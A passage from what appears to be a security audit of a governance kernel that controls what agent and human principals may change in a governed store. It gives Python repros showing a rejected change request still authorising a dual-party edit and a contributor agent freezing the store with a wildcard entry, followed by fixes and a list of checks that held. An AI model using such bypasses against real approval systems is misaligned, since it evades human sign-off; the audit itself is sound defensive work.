ev_tgt = {"type": "entity.revised", "subject": "system.methanol_injection", "status": None,
          "payload": {"change_request": "cr.rej", "data": {"pre_wave_tag": "R1"}}}
h = canonical_payload_hash(ev_tgt)
st1 = apply_event(st1, {"type": "approval.recorded", "subject": "cr.rej", "status": None, "payload": {"decision": "approved", "target_version": 2, "payload_hash": h}}, party_a)
st1 = apply_event(st1, {"type": "approval.recorded", "subject": "cr.rej", "status": None, "payload": {"decision": "approved", "target_version": 2, "payload_hash": h}}, party_b)
print("rejected CR mediates dual-party edit:", decide(st1, ev_tgt, worker))
```
- **Observed Result:** `rejected CR mediates dual-party edit: Decision(allow=True, reasons=[])`
- **Suggested Fix:** In `find_dual_party_approvals()` and `find_policy_sod_approval()`, reject any `cr_ent` whose `str((cr_ent.get("data") or {}).get("cr_status") or "").lower()` is in `("rejected", "closed", "cancelled", "withdrawn")` (or require `cr_status` to be in an explicit open/approved allowlist).

---

### F14. Unprivileged `contributor` Agent Can Create Store-Wide Wildcard `missing_input` (`blocks: ["*"]`) on a Governed Store
- **Severity:** Low
- **Violated Spec Rule / Missing Invariant:** Symmetry with Spec Invariants 6 & 7 (`hold_item` and `interface_boundary` creation with wildcards or on a governed store requires `token_bound` `human` `admin`/`reviewer`).
- **Root Cause:** `RULES[("entity.created", "missing_input")]` (`kernel/decide.py:163`) uses `principal="human_if_protected"` and `roles=ARC` instead of `"human_if_governed_or_wildcard"` and `HR`. Any `contributor` agent on a governed store can create a `missing_input` with `blocks: ["*"]` (or empty `data: {}`, which defaults to `["*"]`), freezing all `Verified` promotions and `baseline.created` events store-wide until a human resolves it.
- **Repro:**
```python
from kernel import decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
worker = PRINCIPALS["agent.worker"]

ev_wmi = {"type": "entity.created", "subject": "mi.dos", "status": "Preliminary",
          "payload": {"kind": "missing_input", "data": {"blocks": ["*"]}}}
print("worker creates wildcard missing_input on governed store:", decide(st, ev_wmi, worker))
```
- **Observed Result:** `worker creates wildcard missing_input on governed store: Decision(allow=True, reasons=[])`
- **Suggested Fix:** Require a `token_bound` `human` (`admin`/`reviewer`) whenever creating a `missing_input` with wildcard patterns (`blocks`/`affects`/`scope_targets` containing `*`) or empty unscoped `data` (which defaults to `["*"]`) on a governed store, while continuing to allow targeted `missing_input` creation by contributors if desired.

---

## What Held Up (Including Round 6 Regression Checks)

The following attack surfaces and Round 6 fixes were tested and **held up cleanly**:

1. **Top-level `dict` / `str` subclasses:** Passing `dict` subclasses for `event`, `event["payload"]`, `payload["data"]`, `payload["field_provenance"]`, `payload["overrides"]`, `payload["entity_versions"]`, `payload["policy"]`, `party_actors`, or `party_roles`, or `str` subclasses for controlled string fields (`subject`, `type`, `status`, etc.), is rejected by exact `type(...) is dict` / `type(...) is str` checks.
2. **`bool` vs `int` on `target_version`:** `target_version=True` is rejected because `type(True) is not int`.
3. **Single-path `Verified` via `entity.created` / `entity.revised` / `conflict.resolved` (Round 6 F1, F3):** Direct `status="Verified"` on creation events and status changes via `entity.revised` / `conflict.resolved` are denied; omitting `status` on an already-`Verified` entity properly enforces after-state open-conflict and missing-input checks.
4. **Type confusion on `tags` / `refs` / `targets` (Round 6 F2, F7):** Passing `tuple`, `set`, or `str` for list fields is rejected by `_is_str_list()`.
5. **Restricted glob patterns (Round 6 F16):** Bracket (`[a-z]`), `?`, and mid-string `*` wildcards are rejected by `_valid_pattern()`.
6. **Reserved subjects (Round 6 F11):** Creating an entity with `subject="policy.authority"` or `"store.governance"` is rejected across all 4 creation event types.
7. **Banned nested keys/wrappers (Round 6 F8, F15):** `"conflict_resolution"` at any depth in `field_provenance`, pre-wrapped `{"governing_value", "candidates"}` dicts at any depth in `data` or `conflict.resolved` `value`, and candidate envelopes on `TIER_DATA_KEYS` or special entity kinds are all rejected.
8. **Pure candidate version stability (Round 6 F18):** Pure candidate-only revisions on domain entities leave `version` and `last_actor` unchanged, so pending human approvals bound to `target_version` are not invalidated.
9. **Empty / whitespace `principal.actor` (Round 6 F20) & `policy.updated` SoD `payload_hash` binding (Round 6 F4):** Empty/padded `principal.actor` is rejected, and blank-check / mismatched-hash `policy.updated` approvals are denied.
10. **Batch replay of consumed approvals:** Sequential evaluation in `decide_batch()` properly consumes dual-party and policy SoD approvals on the first event and rejects replay attempts on subsequent events in the same batch.
